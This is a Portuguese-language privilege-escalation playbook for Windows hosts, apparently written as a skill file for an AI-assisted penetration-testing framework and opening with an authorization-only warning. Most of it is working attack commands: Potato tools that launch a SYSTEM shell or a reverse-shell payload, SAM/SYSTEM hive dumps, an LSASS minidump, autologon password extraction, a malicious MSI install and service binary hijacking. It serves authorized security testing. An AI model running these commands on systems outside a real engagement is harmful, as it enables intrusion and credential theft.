---
name: windows-privesc
description: Escalada de privilegio local em host Windows - familia Potato via SeImpersonate/SeAssignPrimaryToken (PrintSpoofer, GodPotato, JuicyPotatoNG, RoguePotato, DCOMPotato), outros privilegios de token, servicos mal configurados, AlwaysInstallElevated, credenciais salvas e AutoLogon, UAC bypass e coleta de credenciais (LSASS, SAM, LSA, DPAPI).
license: Apache-2.0
metadata:
  author: anubis
  category: privilege-escalation
---

# Escalada de privilegio local - Windows

> Só com autorizacao. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Se o alvo nao esta in-scope, pare.

## Quando usar
Use quando voce ja executa comando num host Windows como usuario sem privilegio ou
como conta de servico (IIS ``iis apppool``, MSSQL ``svc_sql``, ``LOCAL SERVICE``,
``NETWORK SERVICE``) e precisa chegar a ``NT AUTHORITY\SYSTEM`` ou a admin local
naquele host. O caso mais comum e tambem o mais direto: uma conta de servico que
carrega ``SeImpersonatePrivilege`` (MSSQL, IIS) escala para SYSTEM com a familia
Potato em segundos. Nao e sobre o dominio - e sobre o host local; quando o SYSTEM
sai e voce coleta hash ou credencial de servico, ai sim encadeie com
`active-directory` e `netexec` para o pivo.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o host ja
  comprometido precisa estar in-scope antes de qualquer acao local.
- Execucao de comando no alvo (shell, WinRM, MSSQL ``xp_cmdshell``, agente) e um
  diretorio gravavel (ex.: ``C:\Windows\Temp``, ``C:\Users\Public``) para subir o
  arsenal servido de ``/opt/privesc``.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``). Dump
  de LSASS e UAC bypass sao ruidosos e disparam EDR: use com approval.

## Procedimento
Privesc local em Windows e, na esmagadora maioria, abuso de privilegio de token ou
de ma configuracao - nao exploit de kernel. O primeiro reflexo e sempre
``whoami /priv``: se aparecer ``SeImpersonatePrivilege`` ou
``SeAssignPrimaryTokenPrivilege`` habilitado (o caso de toda conta de servico
MSSQL/IIS), a familia Potato leva a SYSTEM em segundos e o resto nem precisa entrar.
So quando o token nao ajuda e que voce enumera servicos mal configurados,
credenciais salvas e os outros privilegios especiais. Kernel e sempre o ultimo
cartao, por ser o mais ruidoso e o que pode derrubar o host.

### Fase 0 - Orientacao rapida
```
whoami /all                 # usuario, grupos, SIDs e PRIVILEGIOS (o mais importante)
whoami /priv                # foco: Se* habilitados
systeminfo                  # versao, build, hotfixes (para wesng)
net user; net localgroup administrators
ipconfig /all; netstat -ano
```
O ``whoami /priv`` e o que decide o caminho inteiro: se o Potato esta na mesa, voce
pula direto para a Fase 1. O ``systeminfo`` so e relevante la na frente, para casar
build e hotfix no wesng se nada mais funcionar.

### Fase 1 - O caminho principal: privilegios de token

#### SeImpersonate / SeAssignPrimaryToken -> familia Potato
Se ``whoami /priv`` mostra ``SeImpersonatePrivilege`` ou
``SeAssignPrimaryTokenPrivilege`` como ``Enabled`` (padrao em ``svc_sql``,
``iis apppool\*``, ``LOCAL SERVICE``, ``NETWORK SERVICE``), escolha o Potato certo
pela versao do Windows. Todos servidos de ``/opt/privesc``.

- **PrintSpoofer** (``PrintSpoofer64.exe``) - abusa do spooler via named pipe.
  Simples e confiavel em Windows 10/Server 2016-2019. Primeira opcao quando o
  spooler esta ativo.
  ```
  PrintSpoofer64.exe -i -c cmd                 # shell SYSTEM interativo
  PrintSpoofer64.exe -c "C:\Windows\Temp\rev.exe"
  ```
- **GodPotato** (``GodPotato-NET4.exe``) - abusa de DCOM/RPC; cobre Windows 8 a 11 e
  Server 2012 a 2022, a opcao mais universal hoje. Requer .NET Framework
  (use ``GodPotato-NET4.exe``; ha NET35/NET2 para alvos antigos).
  ```
  GodPotato-NET4.exe -cmd "cmd /c whoami"
  GodPotato-NET4.exe -cmd "C:\Windows\Temp\rev.exe"
  ```
- **JuicyPotatoNG** (``JuicyPotatoNG.exe``) - sucessor do JuicyPotato; util quando
  PrintSpoofer nao serve e ha CLSID/porta utilizavel.
  ```
  JuicyPotatoNG.exe -t * -p "C:\Windows\Temp\rev.exe"
  ```
- **RoguePotato** - quando o host nao resolve o named pipe local; precisa de um
  redirector OXID na porta 135 (socat via host atacante alcancavel).
- **DCOMPotato** - variante para servicos com ``SeImpersonate`` via objetos DCOM
  especificos de servico; alternativa quando os demais sao bloqueados.

Regra de escolha: tente ``PrintSpoofer64.exe`` primeiro (spooler ativo); se falhar,
``GodPotato-NET4.exe`` (mais universal); depois ``JuicyPotatoNG``; RoguePotato so
quando precisa do redirector OXID externo. A razao da ordem e cobertura e
simplicidade: PrintSpoofer nao precisa de nada externo, GodPotato pega quase todo
Windows atual, e RoguePotato fica por ultimo porque depende de alcancar um redirector
na 135, o que nem sempre voce tem.

#### Outros privilegios de token
- **SeBackupPrivilege / SeRestorePrivilege** - le qualquer arquivo ignorando DACL;
  copie as hives SAM e SYSTEM e extraia os hashes offline:
  ```
  reg save HKLM\SAM C:\Windows\Temp\sam.save
  reg save HKLM\SYSTEM C:\Windows\Temp\system.save
  # offline: secretsdump.py -sam sam.save -system system.save LOCAL
  ```
  Ou use ``robocopy /b`` / ``diskshadow`` para copiar ``ntds.dit`` num DC.
- **SeDebugPrivilege** - abra qualquer processo; dump de LSASS para extrair
  credenciais (ver Fase 4), ou injete em processo SYSTEM.
- **SeTakeOwnershipPrivilege** - assuma a posse de um arquivo/chave de SYSTEM (ex.:
  um binario de servico), reescreva a DACL e substitua por payload.

Esses tres sao o plano B quando nao ha SeImpersonate: nenhum e Potato, mas cada um
da SYSTEM por outro caminho (ler segredo do disco, abrir processo, tomar posse de
binario). SeBackup em particular e silencioso: ``reg save`` nao toca o LSASS e nao
acende EDR do mesmo jeito que um minidump.

### Fase 2 - Servicos e instalacao mal configurados
- **Unquoted service path** - caminho de servico com espaco e sem aspas (ex.:
  ``C:\Program Files\A B\svc.exe``) e diretorio gravavel no meio: plante
  ``C:\Program.exe`` ou ``C:\Program Files\A.exe``. Reinicie o servico se puder.
  ```
  wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" | findstr /i /v """
  ```
- **Permissoes fracas de servico** - ``SERVICE_CHANGE_CONFIG`` ou
  ``SERVICE_ALL_ACCESS`` para seu usuario: aponte o ``binPath`` para seu payload.
  ```
  sc qc <svc>; accesschk.exe -uwcqv <usuario> <svc>
  sc config <svc> binPath= "C:\Windows\Temp\rev.exe" & sc stop <svc> & sc start <svc>
  ```
- **binPath / binario do servico gravavel** - substitua o executavel do servico se a
  pasta/arquivo for gravavel por voce, e reinicie.
- **DLL hijacking** - servico ou app privilegiado carrega DLL por nome sem caminho
  absoluto e um diretorio do caminho de busca e gravavel: plante a DLL.
- **AlwaysInstallElevated** - se as duas chaves estao em 1 (HKLM e HKCU), qualquer
  ``.msi`` instala como SYSTEM:
  ```
  reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
  reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
  msiexec /quiet /qn /i C:\Windows\Temp\evil.msi
  ```
- **Scheduled tasks** - tarefa agendada de SYSTEM que executa script/binario
  gravavel por voce: substitua o alvo e aguarde (ou dispare) a tarefa.
  ```
  schtasks /query /fo LIST /v | findstr /i "SYSTEM Task To Run"
  ```

O gargalo em quase todos esses vetores e permissao de escrita confirmada: um
unquoted path so vale se algum diretorio do caminho for gravavel pelo seu usuario, e
uma permissao fraca de servico so vale se voce de fato puder reconfigurar ou
reiniciar. Confirme com ``accesschk``/``icacls`` antes de reportar - "parece
gravavel" nao e finding.

### Fase 3 - Credenciais salvas e AutoLogon
- **AutoLogon no registro (Winlogon)** - credencial em claro no registro:
  ```
  reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" ^
    /v DefaultUserName & reg query "...\Winlogon" /v DefaultPassword
  ```
  ``DefaultPassword`` sob Winlogon entrega a senha do usuario de autologon (o caso
  classico de um host com ``svc_sql`` + autologon configurado).
- **Credential Manager** - ``cmdkey /list`` mostra credenciais salvas; use
  ``runas /savecred`` para executar como o usuario guardado.
- **Arquivos unattend / sysprep** - ``C:\Windows\Panther\Unattend.xml``,
  ``Autounattend.xml``, ``sysprep.inf``: senhas em claro ou base64.
- **GPP cpassword** - ``Groups.xml`` em SYSVOL (ou cache local) com ``cpassword``
  decifravel por chave AES publica (``gpp-decrypt``).
- **Outros** - PowerShell history
  (``%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt``),
  arquivos ``web.config``/``.config`` com connection strings, chaves em
  ``C:\Users\*\.ssh`` e ``.aws``, scripts de logon.

Credencial salva muitas vezes e o atalho que pula a escalada de token inteira: um
``DefaultPassword`` de autologon ou uma connection string num ``web.config`` ja pode
ser admin local ou conta de dominio. Colha tudo isso cedo, porque e barato e
silencioso, e amarre cada segredo a uma identidade real na hora de reportar.

### Fase 4 - Coleta de credenciais (ja com privilegio, para pivo)
- **LSASS** - dump da memoria para extrair hashes/tickets (ruidoso, dispara EDR):
  ```
  # via comando nativo (menos detectado que mimikatz as vezes):
  rundll32 C:\Windows\System32\comsvcs.dll, MiniDump <PID_lsass> C:\Windows\Temp\l.dmp full
  # offline: pypykatz lsa minidump l.dmp
  ```
- **SAM + SYSTEM** - hashes de contas locais (ver SeBackup acima); offline com
  ``secretsdump.py -sam sam.save -system system.save LOCAL``.
- **LSA secrets** - ``secretsdump.py`` tambem extrai segredos de servico/DPAPI das
  hives ``SECURITY``+``SYSTEM``.
- **DPAPI** - masterkeys e blobs em ``%APPDATA%\Microsoft\Protect``; decifre com a
  senha/hash do usuario (ex.: credenciais de navegador, RDP salvos).

Essa fase e para depois que voce ja tem SYSTEM/admin e quer material para o pivo. Em
perfil ``quiet``, prefira ``reg save`` de SAM/SYSTEM e extracao offline em vez de
tocar o LSASS: o minidump de LSASS e o gatilho de EDR mais comum do conjunto todo.

### Fase 5 - UAC bypass e exploit de kernel (ultimo recurso, com approval)
- **UAC bypass** - se voce esta num usuario que e admin mas com token filtrado
  (medium integrity), eleve para high integrity sem prompt (ex.: ``fodhelper``,
  ``computerdefaults``, ``sdclt``). Nao e privesc entre contas, e bypass de
  integridade da mesma conta.
- **Exploit de kernel** - so quando nao ha token nem ma configuracao e o perfil
  permite. Case o ``systeminfo`` (build + hotfixes) com um CVE via wesng e dispare o
  PoC publico (ex.: variantes de ``PrintNightmare`` local, CVEs de driver). Pode
  derrubar o host: confirme autorizacao.

Note a distincao: UAC bypass nao sobe de uma conta para outra, so tira o filtro de
integridade de uma conta que ja e admin. Se voce nao e admin, UAC bypass nao e o
caminho - e Potato, servico ou credencial.

### Enumeracao automatica (servida de `/opt/privesc`)
Rode um enumerador e cruze com a conferencia manual; nao conclua so pela cor.
- **winPEAS** (``winPEASx64.exe``, ``winPEAS.bat``, ``winPEAS.ps1``) - varre
  privilegios, servicos, credenciais e caminhos gravaveis:
  ```
  winPEASx64.exe quiet                 # menos ruido
  powershell -ep bypass -f winPEAS.ps1
  ```
- **Seatbelt** (``Seatbelt.exe``, GhostPack) - coleta de dados de seguranca do host:
  ```
  Seatbelt.exe -group=all
  ```
- **PowerUp / SharpUp** (``SharpUp.exe``, GhostPack) - caca focada em vetores de
  privesc (servicos, unquoted path, AlwaysInstallElevated):
  ```
  SharpUp.exe audit
  powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"
  ```
- **Windows Exploit Suggester (wesng)** - casa ``systeminfo`` com CVEs locais:
  ```
  systeminfo > sysinfo.txt       # no alvo
  wes.py sysinfo.txt --exploits-only   # no sandbox, apos `wes.py --update`
  ```

Os enumeradores sao ponto de partida, nao veredito: winPEAS/SharpUp apontam o
candidato, voce confirma a permissao com ``accesschk``/``icacls`` e so entao conclui.
O wesng so e confiavel depois de ``wes.py --update``, senao ele aponta CVE ja
corrigido por hotfix que o ``systeminfo`` nao listou.

### Validacao
1. Mostre o vetor exato: ``whoami /priv`` com o privilegio habilitado, a ma
   configuracao do servico (``sc qc``/``accesschk``), a chave de registro ou o CVE.
2. Prove o privilegio: ``whoami`` retornando ``nt authority\system`` a partir do
   processo elevado, ou leitura/escrita de um recurso so-SYSTEM.
3. Entregue a cadeia inteira: conta inicial, vetor local, passo de escalada, acesso
   resultante, com comando e evidencia em cada salto.
4. Para dump de credencial, amarre o segredo extraido a uma identidade concreta
   (ex.: ``svc_sql`` -> senha de autologon -> admin local).

### Falsos positivos
- ``SeImpersonatePrivilege`` listado mas ``Disabled``: alguns contextos removem o
  privilegio efetivo; confirme ``Enabled`` antes de disparar Potato.
- Unquoted service path real, mas nenhum diretorio do caminho e gravavel pelo seu
  usuario (``icacls``/``accesschk`` para confirmar).
- ``AlwaysInstallElevated`` em apenas uma das duas chaves (precisa HKLM e HKCU).
- winPEAS marcando uma pasta como gravavel que na pratica tem DACL restritiva ao
  rodar.
- CVE sugerido pelo wesng ja corrigido por hotfix que o ``systeminfo`` nao listou
  (base desatualizada): rode ``wes.py --update`` antes.

### Impacto
- SYSTEM/admin local no host: dump de credenciais locais e de dominio em cache,
  persistencia, desabilitacao de defesas, pivo para a rede.
- Credenciais de servico e de autologon que viabilizam movimento lateral e, muitas
  vezes, caminho para o dominio (conta de servico com privilegio no AD).

### Dicas de campo
1. ``whoami /priv`` e sempre o primeiro passo: ``SeImpersonate``/``SeAssignPrimaryToken``
   = Potato imediato. E o caso tipico de ``svc_sql`` e IIS.
2. Ordem Potato: PrintSpoofer -> GodPotato -> JuicyPotatoNG -> RoguePotato (este so
   com redirector OXID externo).
3. Prefira ma configuracao e token a exploit de kernel: mais confiavel e nao derruba
   o host.
4. Dump de LSASS e UAC bypass acendem EDR: em perfil ``quiet``, prefira
   ``reg save`` de SAM/SYSTEM e extracao offline.
5. Em shell nao interativo, use ``-c``/``-cmd`` dos Potatoes para rodar um unico
   comando (reverse shell ou ``whoami`` de prova) e capture a saida.
6. Combine com a skill ``active-directory`` quando o host estiver em dominio e com
   ``netexec`` para reutilizar hashes coletados (pass-the-hash) no pivo.

## Evidência a capturar
- Saida de ``whoami /priv`` / ``whoami /all`` e do enumerador (winPEAS/Seatbelt/
  SharpUp/wesng) com o comando exato que a gerou,
- O vetor (privilegio, ma configuracao de servico, chave de registro ou CVE) com
  contexto,
- Prova de SYSTEM/admin (``whoami`` = nt authority\system) ou credencial extraida,
  registrada no ``exploitation_graph``.

## Saída esperada
Confirmacao verificavel de SYSTEM ou admin local (ou refutacao), com a cadeia
completa da conta inicial ate o privilegio maximo, comandos, PoC minimo e evidencia
vinculada ao finding.
